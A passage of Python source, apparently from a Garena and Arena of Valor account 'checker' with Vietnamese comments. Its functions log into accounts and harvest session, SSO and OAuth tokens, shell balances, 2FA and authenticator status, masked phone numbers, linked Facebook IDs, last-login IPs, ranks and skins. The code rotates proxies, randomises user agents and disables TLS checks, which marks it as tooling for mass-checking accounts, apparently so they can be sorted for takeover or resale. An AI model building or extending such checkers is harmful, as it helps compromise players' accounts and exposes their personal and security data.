    hdr_len = struct.unpack('>H', payload[:2])[0]
    raw_hdr = _proto_decode(payload[2:2+hdr_len])
    hdr = {k: (_proto_get(raw_hdr, k) if isinstance(v, list) else v)
           for k, v in raw_hdr.items()}
    body = payload[2+hdr_len:]
    return hdr, body

def _send_cmd(sock, cmd: int, body: bytes, session_key: bytes, max_tries: int = 5,
              timeout: float = None) -> tuple:
    """Send an encrypted command, skip spontaneous pushes, return matching response.

    Optional per-call timeout restores previous sock timeout afterward so a
    single slow/missing reply cannot burn the whole post-login budget.
    """
    old_to = None
    if timeout is not None:
        try:
            old_to = sock.gettimeout()
            sock.settimeout(float(timeout))
        except Exception:
            old_to = None
    try:
        sock.sendall(_build_enc_frame(cmd, body, session_key))
        for _ in range(max_tries):
            hdr, resp_body = _recv_enc_frame(sock, session_key)
            resp_cmd = hdr.get(4, 0)
            if resp_cmd == cmd:
                return hdr, resp_body
            # Spontaneous push — skip and read next
        return {5: -1}, b''  # give up
    finally:
        if timeout is not None and old_to is not None:
            try:
                sock.settimeout(old_to)
            except Exception:
                pass

# ── Post-login info fetchers ──────────────────────────────────────────────────
def _fetch_login_info(sock, session_key: bytes) -> dict:
    """CMD 276: region, shells, timestamps, FB UID, last-login IP."""
    try:
        hdr, body = _send_cmd(sock, CMD_LOGIN_INFO_GET, b'', session_key, timeout=_TCP_CMD_TIMEOUT)
        if hdr.get(5, 0) != 0:
            return {}
        fields = _proto_decode(body)
        info = {}
        region_raw = _proto_get(fields, 14)
        if region_raw is not None:
            info['region'] = region_raw.decode('utf-8') if isinstance(region_raw, bytes) else str(region_raw)
        ccu = _proto_get(fields, 15)
        if ccu is not None:
            info['ccu'] = ccu
        # field[13]: shells balance (primary; field[1] value unverified — same for multiple accounts)
        acc_raw = _proto_get(fields, 13)
        if isinstance(acc_raw, bytes):
            acc = _proto_decode(acc_raw)
            shells = _proto_get(acc, 1)
            if shells is not None: info['shells'] = shells
            topup = _proto_get(acc, 2)
            if topup is not None: info['topup_time'] = topup
        # Timestamps — field[4]=account creation, field[5]=last login, field[2]=session expiry
        ct = _proto_get(fields, 4)
        if ct is not None: info['created_time'] = ct
        ll = _proto_get(fields, 5)
        if ll is not None: info['last_login'] = ll
        se = _proto_get(fields, 2)
        if se is not None: info['session_expiry'] = se
        # field[17]: Facebook UID + link timestamp
        fb_raw = _proto_get(fields, 17)
        if isinstance(fb_raw, bytes):
            fb_proto = _proto_decode(fb_raw)
            # tag1 thường là FB user id (string/int); quét thêm tag khác nếu shape đổi
            for tag in (1, 2, 3, 4, 5):
                fb_uid_raw = _proto_get(fb_proto, tag)
                uid_s = _normalize_fb_uid(fb_uid_raw)
                if uid_s:
                    # tag2 đôi khi là timestamp — bỏ qua nếu giống unix ts
                    if tag == 2 and uid_s.isdigit() and 1_000_000_000 <= int(uid_s) <= 2_000_000_000:
                        info['fb_link_time'] = int(uid_s)
                        continue
                    info['fb_uid_login'] = uid_s
                    break
            fb_lt = _proto_get(fb_proto, 2)
            if fb_lt is not None and 'fb_link_time' not in info:
                try:
                    info['fb_link_time'] = int(fb_lt)
                except Exception:
                    pass
        elif fb_raw is not None:
            uid_s = _normalize_fb_uid(fb_raw)
            if uid_s:
                info['fb_uid_login'] = uid_s
        # field[18]: last session info {1: unknown, 2: last_session_time, 3: {ip, country}}
        s18_raw = _proto_get(fields, 18)
        if isinstance(s18_raw, bytes):
            s18 = _proto_decode(s18_raw)
            lst = _proto_get(s18, 2)
            if lst is not None: info['last_session_time'] = lst
            ip_raw_msg = _proto_get(s18, 3)
            if isinstance(ip_raw_msg, bytes):
                ip_proto = _proto_decode(ip_raw_msg)
                ip_raw = _proto_get(ip_proto, 2)
                if ip_raw is not None:
                    info['last_session_ip'] = ip_raw.decode('utf-8') if isinstance(ip_raw, bytes) else str(ip_raw)
                cc_raw = _proto_get(ip_proto, 3)
                if cc_raw is not None:
                    info['last_session_country'] = cc_raw.decode('utf-8') if isinstance(cc_raw, bytes) else str(cc_raw)
        return info
    except Exception:
        return {}

def _fetch_user_basic(sock, uid: int, session_key: bytes) -> dict:
    """CMD 289: username, nickname, avatar_id."""
    try:
        user_entry = _pf_varint(1, 0) + _pf_varint(2, uid)  # version=0, uid
        body = _pf_bytes(1, user_entry)
        hdr, resp = _send_cmd(sock, CMD_USER_BASIC_INFO_LIST_GET, body, session_key,
                              timeout=_TCP_CMD_TIMEOUT)
        if hdr.get(5, 0) != 0:
            return {}
        fields = _proto_decode(resp)
        user_entries = _proto_get_all(fields, 1)
        if not user_entries:
            return {}
        first = user_entries[0]
        user_data = _proto_decode(first) if isinstance(first, bytes) else {}
        info = {}
        # tag1=version, tag2=uid, tag3=username, tag4=nickname, tag5=avatar_data
        uid_v = _proto_get(user_data, 2)
        if uid_v is not None:
            info['uid'] = uid_v
        un = _proto_get(user_data, 3)
        if un is not None:
            info['username'] = un.decode('utf-8') if isinstance(un, bytes) else str(un)
        nn = _proto_get(user_data, 4)
        if nn is not None:
            info['nickname'] = nn.decode('utf-8') if isinstance(nn, bytes) else str(nn)
        av = _proto_get(user_data, 5)
        if isinstance(av, bytes) and av:
            info['avatar_raw_len'] = len(av)
        return info
    except Exception:
        return {}


def _fetch_user_full(sock, uid: int, session_key: bytes) -> dict:
    """
    CMD 291 USER_FULL_INFO_LIST_GET — richer profile than 289 when server supports it.

    Live probe (2026-07): GXX returns result=2 (empty) for same body as 289, or
    times out on other layouts. Kept as best-effort short-timeout call.
    """
    try:
        user_entry = _pf_varint(1, 0) + _pf_varint(2, uid)
        body = _pf_bytes(1, user_entry)
        hdr, resp = _send_cmd(
            sock, CMD_USER_FULL_INFO_LIST_GET, body, session_key,
            timeout=2, max_tries=1,
        )
        result_code = hdr.get(5, 0)
        info = {"_cmd": 291, "_result": result_code}
        if result_code != 0 or not resp:
            return info
        fields = _proto_decode(resp)
        entries = _proto_get_all(fields, 1)
        if not entries:
            # flat fields fallback
            info["raw_tags"] = sorted(fields.keys())
            return info
        first = entries[0]
        user_data = _proto_decode(first) if isinstance(first, bytes) else {}
        un = _proto_get(user_data, 3)
        if un is not None:
            info["username"] = un.decode("utf-8") if isinstance(un, bytes) else str(un)
        nn = _proto_get(user_data, 4)
        if nn is not None:
            info["nickname"] = nn.decode("utf-8") if isinstance(nn, bytes) else str(nn)
        # Capture extra tags beyond basic 289 (5+)
        extra = {}
        for tag, val in user_data.items():
            if tag in (1, 2, 3, 4):
                continue
            if isinstance(val, bytes):
                try:
                    s = val.decode("utf-8")
                    if s.isprintable() and len(s) < 120:
                        extra[str(tag)] = s
                        continue
                except Exception:
                    pass
                extra[str(tag)] = f"bytes:{len(val)}"
            else:
                extra[str(tag)] = val
        if extra:
            info["extra"] = extra
        info["_ok"] = True
        return info
    except Exception as exc:
        return {"_cmd": 291, "_error": type(exc).__name__}


def _fetch_gpp_info(sock, session_key: bytes, app_id: int = None) -> dict:
    """
    CMD 337 USER_GPP_INFO_LIST_GET — per-app GPP / game profile payload.

    Live probe: body=app_id(100054) → result=0 but only echoes {app_id}.
    Other bodies timeout/result=2. Best-effort; non-blocking.
    """
    app_id = int(app_id or LIEN_QUAN_APP_ID)
    try:
        body = _pf_varint(1, app_id)
        hdr, resp = _send_cmd(
            sock, CMD_USER_GPP_INFO_LIST_GET, body, session_key,
            timeout=2, max_tries=1,
        )
        result_code = hdr.get(5, 0)
        info = {"_cmd": 337, "_result": result_code, "app_id": app_id}
        if result_code != 0 or not resp:
            return info
        fields = _proto_decode(resp)
        # nested message on tag1
        raw = _proto_get(fields, 1)
        if isinstance(raw, bytes):
            nested = _proto_decode(raw)
            # pure echo of app_id only → not useful
            if list(nested.keys()) == [1] and nested.get(1) == app_id:
                info["echo_only"] = True
                return info
            info["fields"] = {
                str(k): (v.decode("utf-8", errors="replace") if isinstance(v, bytes) and len(v) < 80 else
                         (f"bytes:{len(v)}" if isinstance(v, bytes) else v))
                for k, v in nested.items()
            }
            info["_ok"] = True
        else:
            info["raw_tags"] = sorted(fields.keys())
            if fields:
                info["_ok"] = True
        return info
    except Exception as exc:
        return {"_cmd": 337, "_error": type(exc).__name__, "app_id": app_id}


def _fetch_account_info(sock, session_key: bytes) -> dict:
    """CMD 342: password_secured, email_verified, account_secured, mobile_bound.
    Java protobuf: tag4=password_secured, tag5=email_verified, tag6=account_secured, tag7=mobile_bound.
    Note: many GXX nodes never reply to 342 → short timeout, never block SSO path.
    """
    try:
        hdr, body = _send_cmd(sock, CMD_USER_ACCOUNT_INFO_GET, b'', session_key,
                              timeout=min(4, _TCP_CMD_TIMEOUT), max_tries=2)
        if hdr.get(5, 0) != 0:
            return {}
        fields = _proto_decode(body)
        info = {}
        v = _proto_get(fields, 4)
        if v is not None: info['password_set'] = bool(v)
        v = _proto_get(fields, 5)
        if v is not None: info['email_verified'] = bool(v)
        v = _proto_get(fields, 6)
        if v is not None: info['account_secured'] = bool(v)
        v = _proto_get(fields, 7)
        if v is not None: info['mobile_bound'] = bool(v)
        return info
    except Exception:
        return {}

def _fetch_sso_key(sock, session_key: bytes) -> dict:
    """CMD 442: SSO key for HTTP APIs (also works as account/init session_key)."""
    try:
        hdr, body = _send_cmd(sock, CMD_SSO_KEY_GET, b'', session_key, timeout=_TCP_CMD_TIMEOUT)
        if hdr.get(5, 0) != 0:
            return {}
        fields = _proto_decode(body)
        info = {}
        sso = _proto_get(fields, 1)
        if sso is not None:
            info['sso_key'] = sso.decode('utf-8') if isinstance(sso, bytes) else str(sso)
        exp = _proto_get(fields, 2)
        if exp is not None:
            info['expiry'] = exp
        return info
    except Exception:
        return {}


def _fetch_sso_key_with_retry(sock, session_key: bytes, retries: int = None) -> dict:
    """Retry CMD 442 — sso_key flaky under load / proxy jitter."""
    attempts = _SSO_KEY_RETRIES if retries is None else max(0, int(retries))
    for attempt in range(attempts + 1):
        info = _fetch_sso_key(sock, session_key)
        if (info.get("sso_key") or "").strip():
            return info
        if attempt < attempts:
            time.sleep(0.2 * (attempt + 1))
    return {}


def _fetch_session_token(sock, session_key: bytes, app_id: int = 0) -> dict:
    """CMD 278: HTTP session token — usable as account/init?session_key=..."""
    try:
        body = b'' if not app_id else _pf_varint(1, int(app_id))
        hdr, resp = _send_cmd(sock, CMD_SESSION_TOKEN_GET, body, session_key, timeout=_TCP_CMD_TIMEOUT)
        if hdr.get(5, 0) != 0:
            return {}
        fields = _proto_decode(resp)
        info = {}
        tok = _proto_get(fields, 1)
        if tok is not None:
            info['session_token'] = tok.decode('utf-8') if isinstance(tok, bytes) else str(tok)
        exp = _proto_get(fields, 2)
        if exp is not None:
            info['expiry'] = exp
        return info
    except Exception:
        return {}


def _fetch_recent_games(session_token: str, proxy=None) -> list:
    """
    GameApp recent titles:
      GET garenaapp.garenanow.com/api/user/get_recent_games?session_key=<CMD278>
    """
    if not HAS_REQUESTS or not session_token:
        return []
    try:
        resp = _requests.get(
            "https://garenaapp.garenanow.com/api/user/get_recent_games",
            params={"session_key": session_token},
            verify=False,
            timeout=6,
            proxies=_get_http_proxies(proxy),
        )
        if resp.status_code != 200:
            return []
        data = resp.json()
        if not isinstance(data, dict) or data.get("error"):
            return []
        games = data.get("games") or []
        out = []
        for g in games[:12]:
            if not isinstance(g, dict):
                continue
            out.append({
                "name": g.get("name") or "",
                "game_id": g.get("game_id"),
                "last_use_time": g.get("last_use_time") or 0,
            })
        return out
    except Exception:
        return []


def _fetch_napthe_bundle(sso_key: str, proxy=None) -> dict:
    """
    napthe.vn via authgop (same stack as termgame checkers):
      - get_user_info/multi → shell, UAC, verified, 2FA detail
      - shop/apps/roles?app_id=100054 → server LQ (vd: '1 - Mặt trời')
    """
    if not HAS_REQUESTS or not sso_key:
        return {}
    try:
        sess = _get_http_session(proxy)
        if sess is None:
            return {}
        ua = _random_desktop_browser_ua()
        try:
            sess.cookies.set("sso_key", sso_key, domain=".garena.com")
        except Exception:
            pass
        grant = sess.post(
            "https://authgop.garena.com/oauth/token/grant",
            data=(
                "client_id=10017&response_type=token&redirect_uri="
                "https%3A%2F%2Fnapthe.vn%2F&format=json&id="
                + str(int(time.time() * 1000))
            ),
            headers={
                "User-Agent": ua,
                "Content-Type": "application/x-www-form-urlencoded",
                "Accept": "application/json",
            },
            timeout=8,
            verify=False,
        )
        if grant.status_code != 200:
            return {}
        try:
            gdata = grant.json()
        except Exception:
            return {}
        access_token = (gdata or {}).get("access_token") or ""
        if not access_token:
            return {}
        sess.post(
            "https://napthe.vn/api/auth/inspect_token",
            json={"token": access_token},
            headers={"User-Agent": ua, "Accept": "application/json"},
            timeout=8,
            verify=False,
        )
        info = {}
        try:
            multi = sess.get(
                "https://napthe.vn/api/auth/get_user_info/multi",
                headers={"User-Agent": ua, "Accept": "application/json"},
                timeout=8,
                verify=False,
            )
            if multi.status_code == 200:
                m = multi.json() or {}
                oauth = m.get("oauth") or {}
                if isinstance(oauth, dict):
                    info["username"] = oauth.get("username") or ""
                    info["shell_balance"] = oauth.get("shell_balance")
                    info["uac"] = (oauth.get("uac") or "").strip().upper()
                    info["is_garena_verified"] = bool(oauth.get("is_garena_verified"))
                    info["uid"] = oauth.get("uid")
                    tsv = oauth.get("two_step_verify_status") or {}
                    if isinstance(tsv, dict):
                        info["two_step_verify"] = tsv.get("two_step_verify_enable") or 0
                        info["authenticator_enable"] = tsv.get("authenticator_enable") or 0
                        info["otp_verify_enable"] = tsv.get("otp_verify_enable") or 0
                        info["mobile_enable"] = tsv.get("mobile_enable") or 0
                        mob = (tsv.get("display_mobile_no") or "").strip()
                        if mob:
                            info["display_mobile_no"] = mob
        except Exception:
            pass
        try:
            roles = sess.get(
                "https://napthe.vn/api/shop/apps/roles",
                params={"app_id": str(LIEN_QUAN_APP_ID), "language": "vi", "source": "pc"},
                headers={"User-Agent": ua, "Accept": "application/json"},
                timeout=8,
                verify=False,
            )
            if roles.status_code == 200:
                rd = roles.json() or {}
                lst = rd.get(str(LIEN_QUAN_APP_ID)) or rd.get(LIEN_QUAN_APP_ID) or []
                if isinstance(lst, list) and lst:
                    role0 = lst[0] if isinstance(lst[0], dict) else {}
                    info["aov_server"] = (role0.get("server") or "").strip()
                    info["aov_server_id"] = role0.get("server_id")
                    info["aov_role"] = (role0.get("role") or "").strip()
                    info["aov_open_id"] = role0.get("open_id") or ""
                    info["aov_roles"] = lst[:5]
        except Exception:
            pass
        return info
    except Exception:
        return {}

def _normalize_fb_uid(v) -> str:
    """
    Chuẩn hoá Facebook user id (số / string) từ mọi nguồn Garena.
    Bỏ giá trị rỗng, 0, null, và timestamp giả.
    """
    if v is None or v is False:
        return ""
    if isinstance(v, bytes):
        try:
            v = v.decode("utf-8", errors="ignore")
        except Exception:
            v = str(v)
    if isinstance(v, (int, float)):
        try:
            iv = int(v)
        except Exception:
            return ""
        if iv <= 0:
            return ""
        # unix ts (2001–2033) không phải FB uid hợp lệ cho hiển thị link
        if 1_000_000_000 <= iv <= 2_100_000_000:
            return ""
        return str(iv)
    s = str(v).strip()
    if not s or s.lower() in {"0", "null", "none", "undefined", "false", "n/a", "-"}:
        return ""
    # dict lồng: {"fb_uid": "..."} / {"id": "..."}
    if s.startswith("{") and "fb" in s.lower():
        try:
            import ast
            # không parse JSON lỏng — chỉ lấy digits dài
            m = re.search(r"(?:fb_uid|facebook_id|fb_id|user_id|uid|id)[\"']?\s*[:=]\s*[\"']?(\d{5,})", s, re.I)
            if m:
                return m.group(1)
        except Exception:
            pass
    # chỉ giữ chuỗi số FB (thường ≥ 5 chữ số) hoặc app-scoped id
    if re.fullmatch(r"\d{5,}", s):
        return s
    # một số payload có prefix "fb:" / "facebook:"
    m = re.search(r"(?:fb|facebook)[:\s=_-]*(\d{5,})", s, re.I)
    if m:
        return m.group(1)
    m2 = re.search(r"\b(\d{8,})\b", s)
    if m2:
        return m2.group(1)
    return ""


def _extract_fb_uid_from_obj(obj, depth: int = 0) -> str:
    """Quét dict/list tìm Facebook uid."""
    if depth > 4 or obj is None:
        return ""
    if isinstance(obj, (str, int, float, bytes)):
        return _normalize_fb_uid(obj)
    if isinstance(obj, dict):
        for k in (
            "fb_uid", "fbUid", "facebook_id", "facebookId", "facebook_uid",
            "fb_id", "fbId", "user_id", "userId", "uid", "id", "open_id", "openid",
        ):
            if k in obj:
                u = _normalize_fb_uid(obj.get(k))
                if u:
                    return u
        for k, v in obj.items():
            lk = str(k).lower()
            if any(x in lk for x in ("fb", "facebook")) and not any(
                x in lk for x in ("time", "date", "link_time", "icon", "url", "avatar", "name", "username")
            ):
                u = _normalize_fb_uid(v) if not isinstance(v, (dict, list)) else _extract_fb_uid_from_obj(v, depth + 1)
                if u:
                    return u
        for v in obj.values():
            if isinstance(v, (dict, list)):
                u = _extract_fb_uid_from_obj(v, depth + 1)
                if u:
                    return u
    if isinstance(obj, (list, tuple)):
        for it in obj[:20]:
            u = _extract_fb_uid_from_obj(it, depth + 1)
            if u:
                return u
    return ""


def _finalize_fb_fields(result: dict) -> None:
    """Gộp fb_uid từ mọi nguồn → result['fb_uid'] (string) + fb_linked."""
    if not isinstance(result, dict):
        return
    candidates = [
        result.get("fb_uid"),
        result.get("fb_uid_login"),
        result.get("fb_uid_from_init"),
        result.get("facebook_id"),
        result.get("fb_id"),
    ]
    # nested objects
    for key in ("fb_account", "fb_account_name", "_acct_sec", "user_info"):
        v = result.get(key)
        if isinstance(v, dict):
            candidates.append(_extract_fb_uid_from_obj(v))
        elif isinstance(v, str) and v.isdigit():
            candidates.append(v)
    uid = ""
    for c in candidates:
        uid = _normalize_fb_uid(c)
        if uid:
            break
    if uid:
        result["fb_uid"] = uid
        result["fb_linked"] = True
    elif result.get("fb_linked") or result.get("fb_account_name"):
        result["fb_linked"] = True


def _fetch_fb_info(sock, session_key: bytes) -> dict:
    """CMD 467: Facebook linked + UUID (fb_uid) nếu có."""
    try:
        body = _pf_str(1, "")
        hdr, resp = _send_cmd(sock, CMD_FB_USER_INFO_GET, body, session_key, timeout=_TCP_CMD_TIMEOUT)
        if hdr.get(5, 0) != 0:
            return {'fb_linked': False}
        fields = _proto_decode(resp)
        out = {'fb_linked': False}
        # top-level tags đôi khi chứa uid thẳng
        for tag in (1, 2, 3, 4, 5, 6):
            raw = _proto_get(fields, tag)
            if raw is None:
                continue
            if isinstance(raw, bytes) and len(raw) > 2:
                # nested protobuf message
                try:
                    nested = _proto_decode(raw)
                    for ntag in (1, 2, 3, 4, 5):
                        uid = _normalize_fb_uid(_proto_get(nested, ntag))
                        if uid:
                            out['fb_linked'] = True
                            out['fb_uid'] = uid
                            return out
                    # nested non-empty ⇒ linked nhưng chưa parse được uid
                    if nested and not out.get('fb_uid'):
                        out['fb_linked'] = True
                        # brute: mọi leaf
                        for nv in nested.values():
                            if isinstance(nv, list):
                                for item in nv:
                                    uid = _normalize_fb_uid(item)
                                    if uid:
                                        out['fb_uid'] = uid
                                        return out
                            else:
                                uid = _normalize_fb_uid(nv)
                                if uid:
                                    out['fb_uid'] = uid
                                    return out
                except Exception:
                    uid = _normalize_fb_uid(raw)
                    if uid:
                        out['fb_linked'] = True
                        out['fb_uid'] = uid
                        return out
            else:
                uid = _normalize_fb_uid(raw)
                if uid:
                    out['fb_linked'] = True
                    out['fb_uid'] = uid
                    return out
        return out
    except Exception:
        return {'fb_linked': False}

def _fetch_oauth_token(sock, session_key: bytes, app_id: int, response_type: int = 2) -> dict:
    """CMD 439: get OAuth token for a specific app. response_type: 1=CODE, 2=TOKEN."""
    try:
        body = (
            _pf_varint(1, app_id) +
            _pf_str(2, "") +
            _pf_varint(3, response_type) +
            _pf_str(4, "") +
            _pf_varint(5, 0) +
            _pf_varint(6, CLIENT_PLATFORM_ANDROID)
        )
        hdr, resp = _send_cmd(sock, CMD_APP_OAUTH_LOGIN, body, session_key, timeout=_TCP_CMD_TIMEOUT)
        if hdr.get(5, 0) != 0:
            return {}
        fields = _proto_decode(resp)
        info = {}
        tok = _proto_get(fields, 1)
        if tok is not None:
            info['access_token'] = tok.decode('utf-8') if isinstance(tok, bytes) else str(tok)
        oid = _proto_get(fields, 4)
        if oid is not None:
            info['open_id'] = oid.decode('utf-8') if isinstance(oid, bytes) else str(oid)
        return info
    except Exception:
        return {}


# ── AOV Camp (kg-camp / kgvn-api) rank: roleJobName + rankGradeStar ──────────
# Screenshot reverse: getselfuserinfo → data.role.userGameInfo
#   roleJobName="T.Anh V", rankGradeStar=2, roleJob="22",
#   roleJobIcon=https://kg-camp.mobagarena.com/aov/grade_level_icon/22.png
# Auth chuẩn: MSDK itopencodeparam từ game WebView. Checker thử access_token AoV.
_KGCAMP_API_HOSTS = (
    "https://kgvn-api.mobagarena.com",
    "https://kg-api.mobagarena.com",
)
_KGCAMP_ORIGINS = (
    "https://kgvn-camp.mobagarena.com",
    "https://kg-camp.mobagarena.com",
)
# roleJob id → tên rank (bổ sung khi biết; 22 xác nhận từ capture = T.Anh V)
_AOV_ROLEJOB_NAME = {
    1: "Đồng III", 2: "Đồng II", 3: "Đồng I",
    4: "Bạc III", 5: "Bạc II", 6: "Bạc I",
    7: "Vàng III", 8: "Vàng II", 9: "Vàng I",
    10: "Bạch Kim III", 11: "Bạch Kim II", 12: "Bạch Kim I",
    13: "Kim Cương III", 14: "Kim Cương II", 15: "Kim Cương I",
    16: "T.Anh V", 17: "T.Anh IV", 18: "T.Anh III", 19: "T.Anh II", 20: "T.Anh I",
    21: "T.Anh V", 22: "T.Anh V", 23: "T.Anh IV", 24: "T.Anh III", 25: "T.Anh II", 26: "T.Anh I",
    27: "Cao Thủ", 28: "Chiến Tướng", 29: "Chiến Thần", 30: "Thách Đấu",
    31: "Chiến Thần", 32: "Thách Đấu",
}


def _parse_kgcamp_rank_payload(data) -> dict:
    """
    Parse response getselfuserinfo / login / cardinfo → rank fields.
    Shape (captured):
      {code:0, data:{role:{userGameInfo:{roleJob, roleJobName, rankGradeStar, roleJobIcon}, characterName, ...}}}
    hoặc top-level role (không bọc data).
    """
    if not isinstance(data, dict):
        return {}
    # unwrap code/data
    root = data
    if isinstance(data.get("data"), dict):
        root = data.get("data") or data
    role = root.get("role") if isinstance(root.get("role"), dict) else root
    if not isinstance(role, dict):
        return {}

    ugi = role.get("userGameInfo") or role.get("user_game_info") or {}
    if not isinstance(ugi, dict):
        ugi = {}

    # nested alternate locations
    if not ugi:
        for k in ("gameInfo", "game_info", "rankInfo", "rank_info"):
            if isinstance(role.get(k), dict):
                ugi = role.get(k)
                break

    out = {}
    name = (
        ugi.get("roleJobName")
        or ugi.get("role_job_name")
        or ugi.get("rankName")
        or ugi.get("rank_name")
        or ""
    )
    name = str(name).strip() if name else ""

    job_raw = ugi.get("roleJob") if ugi.get("roleJob") is not None else ugi.get("role_job")
    try:
        job_id = int(job_raw) if job_raw is not None and str(job_raw).strip() != "" else 0
    except Exception:
        job_id = 0

    stars = 0
    for sk in ("rankGradeStar", "rank_grade_star", "rankStar", "rank_star", "star", "stars", "gradeStar"):
        if ugi.get(sk) is None and role.get(sk) is None:
            continue
        try:
            stars = int(ugi.get(sk) if ugi.get(sk) is not None else role.get(sk))
            if stars < 0:
                stars = 0
            break
        except Exception:
            continue

    icon = (
        ugi.get("roleJobIcon")
        or ugi.get("role_job_icon")
        or ""
    )
    # suy ra job id từ icon URL .../grade_level_icon/22.png
    if not job_id and icon:
        m = re.search(r"grade_level_icon/(\d+)\.(?:png|jpg|webp)", str(icon), re.I)
        if m:
            try:
                job_id = int(m.group(1))
            except Exception:
                pass

    if not name and job_id:
        name = _AOV_ROLEJOB_NAME.get(job_id, "")

    char_name = (
        role.get("characterName")
        or role.get("character_name")
        or role.get("roleName")
        or ugi.get("roleName")
        or ""
    )
    if isinstance(char_name, str):
        char_name = char_name.strip()

    if name or stars or job_id:
        out["rank"] = name
        out["rank_stars"] = stars if stars > 0 else 0
        out["role_job"] = job_id
        out["role_job_icon"] = str(icon or "")
        if char_name:
            out["name"] = char_name
        out["_source"] = "kgcamp"
        out["_raw_ugi"] = ugi
    return out


def _fetch_kgcamp_rank(access_token: str = "", open_id: str = "", proxy=None,
                       sso_key: str = "") -> dict:
    """
    Gọi AOV Camp API (kgvn-api) lấy rank đúng như capture:
      roleJobName + rankGradeStar (vd T.Anh V + 2 sao).

    Lưu ý: API chuẩn cần MSDK itopencodeparam từ WebView game.
    Checker thử access_token AoV / sso_key như Msdk-Itopencodeparam —
    nếu server chấp nhận thì ra rank; fail thì {} (không raise).
    """
    if not HAS_REQUESTS:
        return {}
    token_candidates = []
    for t in (access_token, sso_key):
        t = str(t or "").strip()
        if t and t not in token_candidates:
            token_candidates.append(t)
    oid = str(open_id or "").strip()
    if not token_candidates and not oid:
        return {}

    ua = _random_android_browser_ua()
    # Giữ ít combo: host VN + origin VN + channel Garena thường dùng + path chính
    host = _KGCAMP_API_HOSTS[0]
    origin = _KGCAMP_ORIGINS[0]
    channel_ids = ("3", "131")
    paths = (
        "/api/user/game/getselfuserinfo",
        "/api/user/login",
        "/api/user/home/game/selfcardinfo",
    )

    try:
        sess = _get_http_session(proxy)
        if sess is None:
            return {}
    except Exception:
        return {}

    for token in (token_candidates or [""]):
        bodies = []
        if token and oid:
            bodies = [
                {},
                {"access_token": token, "openid": oid},
                {"token": token, "openid": oid, "gameid": "1137", "channelid": "3"},
            ]
        elif token:
            bodies = [{}, {"access_token": token}, {"token": token, "gameid": "1137"}]
        else:
            bodies = [{"openid": oid, "gameid": "1137"}]

        for ch in channel_ids:
            headers = {
                "User-Agent": ua,
                "Accept": "application/json, text/plain, */*",
                "Content-Type": "application/json",
                "Origin": origin,
                "Referer": origin + "/app",
                "Camp-Source": "AOV-CAMP",
                "Camp-Authtype": "msdk",
                "Aov-Region": "1137",
                "Aov-Language": "vi",
                "Msdk-Gameid": "1137",
                "Msdk-Channelid": ch,
                "Msdk-Os": "1",
                "areaid": "1011",
                "logicworldid": "1011",
            }
            if token:
                headers["Msdk-Itopencodeparam"] = token
                headers["Access-Token"] = token
            if oid:
                headers["Openid"] = oid
                headers["Msdk-Openid"] = oid

            for path in paths:
                for body in bodies:
                    try:
                        resp = sess.post(
                            host + path,
                            headers=headers,
                            json=body if body is not None else {},
                            verify=False,
                            timeout=8,
                        )
                    except Exception:
                        continue
                    if resp.status_code not in (200, 201):
                        continue
                    try:
                        data = resp.json()
                    except Exception:
                        continue
                    if not isinstance(data, dict):
                        continue
                    code = data.get("code")
                    if code not in (None, 0, "0", "OK", "ok", "success"):
                        if not (isinstance(data.get("data"), dict) or data.get("role")):
                            continue
                    parsed = _parse_kgcamp_rank_payload(data)
                    if parsed.get("rank") or parsed.get("rank_stars") or parsed.get("role_job"):
                        parsed["_api"] = host + path
                        return parsed
                    if path.endswith("/login") and (
                        data.get("encryption")
                        or (isinstance(data.get("data"), dict) and data["data"].get("encryption"))
                    ):
                        try:
                            resp2 = sess.post(
                                host + "/api/user/game/getselfuserinfo",
                                headers=headers,
                                json={},
                                verify=False,
                                timeout=8,
                            )
                            if resp2.status_code == 200:
                                parsed = _parse_kgcamp_rank_payload(resp2.json())
                                if parsed.get("rank") or parsed.get("rank_stars") or parsed.get("role_job"):
                                    parsed["_api"] = host + "/api/user/game/getselfuserinfo"
                                    return parsed
                        except Exception:
                            pass
    return {}

def _truthy_mask(val) -> bool:
    """True nếu mask email/SĐT/CCCD có nội dung thật (không chỉ * / rỗng)."""
    if val is None:
        return False
    s = str(val).strip()
    if not s or s.lower() in {"null", "none", "undefined", "n/a", "-"}:
        return False
    # còn ít nhất 1 ký tự không phải mask/separator
    core = re.sub(r"[\s\*xX\#\-\._@+]", "", s)
    return bool(core)


def _is_empty_val(v) -> bool:
    """Placeholder rỗng / 0 / false / error-string — không được đè field tốt."""
    if v is None:
        return True
    if isinstance(v, bool):
        return v is False
    if isinstance(v, (int, float)):
        return v == 0
    if isinstance(v, (str, bytes, bytearray)):
        s = str(v).strip()
        if not s:
            return True
        return s.lower() in {
            "null", "none", "undefined", "n/a", "na", "-", "error", "fail",
            "timeout", "unknown", "0", "false", "no",
        }
    if isinstance(v, (list, tuple, set, dict)):
        return len(v) == 0
    return False


def _prefer_str_field(cur, new, maskish: bool = False):
    """Giữ chuỗi tốt hơn; new rỗng không wipe cur."""
    if _is_empty_val(new):
        return cur
    if _is_empty_val(cur):
        return new
    if maskish:
        if _truthy_mask(new) and (
            not _truthy_mask(cur) or len(str(new).strip()) > len(str(cur).strip())
        ):
            return new
        return cur
    # ưu tiên dài hơn nếu cả hai có nội dung
    try:
        if len(str(new).strip()) > len(str(cur).strip()) * 1.25:
            return new
    except Exception:
        pass
    return cur


def _prefer_max_int(cur, new, default: int = 0) -> int:
    try:
        c = int(cur if cur is not None else default)
    except Exception:
        c = default
    try:
        n = int(new if new is not None else default)
    except Exception:
        n = default
    return n if n > c else c


def _prefer_true_flag(cur, new) -> bool:
    return bool(cur) or bool(new)


def _merge_skins_prefer(old, new) -> dict:
    """
    Gộp aov_skins: không để partial (total=0 / thiếu list) đè bản đầy đủ.
    Counters = max; list fields (ownedItemIdList, ss_list, …) giữ bản dài hơn
    kể cả khi phía kia có _skins_ok.
    """
    o = old if isinstance(old, dict) else {}
    n = new if isinstance(new, dict) else {}
    if not n:
        return dict(o) if o else {}
    if not o:
        return dict(n)
    try:
        to = int(o.get("total_skins") or 0)
    except Exception:
        to = 0
    try:
        tn = int(n.get("total_skins") or 0)
    except Exception:
        tn = 0

    def _list_len(d, k):
        v = d.get(k) if isinstance(d, dict) else None
        return len(v) if isinstance(v, (list, tuple)) else 0

    def _richness(d, tot):
        s = int(tot or 0) * 10
        if d.get("_skins_ok"):
            s += 5
        for k in ("ownedItemIdList", "ss_list", "sss_list", "anime_list", "other_list", "user_packs"):
            s += min(_list_len(d, k), 80)
        return s

    # Chọn base theo total, rồi richness — KHÔNG replace mù vì chỉ _skins_ok
